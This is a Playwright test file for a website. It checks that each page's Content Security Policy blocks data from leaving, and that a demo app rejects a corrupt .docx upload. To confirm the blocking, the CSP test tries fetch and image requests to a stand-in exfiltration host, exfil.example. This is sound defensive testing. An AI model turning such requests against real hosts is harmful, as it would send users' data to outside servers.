import { expect, test } from '@playwright/test';

/** La CSP de cada página: si un script ajeno se colara, no podría mandar datos fuera. */
for (const path of ['/', '/contact/', '/projects/', '/demos/inkeleon/', '/es/muestras/tierra-alta/']) {
  test(`CSP cierra la salida de datos en ${path}`, async ({ page }) => {
    await page.goto(path);
    const csp = (await page.locator('meta[http-equiv="content-security-policy"]').getAttribute('content'))!;
    const names = csp.split(';').map((d) => d.trim().split(' ')[0]).filter(Boolean);
    expect(new Set(names).size, 'directiva repetida: el navegador ignora la segunda').toBe(names.length);
    expect(names).toEqual(expect.arrayContaining(['default-src', 'connect-src', 'img-src']));
    const leaked = await page.evaluate(async () => {
      const get = fetch('https://exfil.example/?d=1').then(() => 'fetch', () => null);
      const blocked = new Promise<string | null>((done) => {
        document.addEventListener('securitypolicyviolation', (e) => { if (e.effectiveDirective === 'img-src') done(null); });
        setTimeout(() => done('img'), 2000);
      });
      new Image().src = 'https://exfil.example/x.png';
      return [await get, await blocked].filter(Boolean);
    });
    expect(leaked).toEqual([]);
  });
}

test('Inkeleon rechaza un .docx que no es un ZIP válido', async ({ page }) => {
  await page.goto('/demos/inkeleon/app/?as=ana#/');
  await page.waitForSelector('#view-list:not([hidden])');
  await page.locator('#import-input').setInputFiles({ name: 'x.docx', mimeType: 'application/octet-stream', buffer: Buffer.from('nada de zip por aquí, solo texto') });
  await expect(page.getByText('damaged or is not a Word document')).toBeVisible();
});
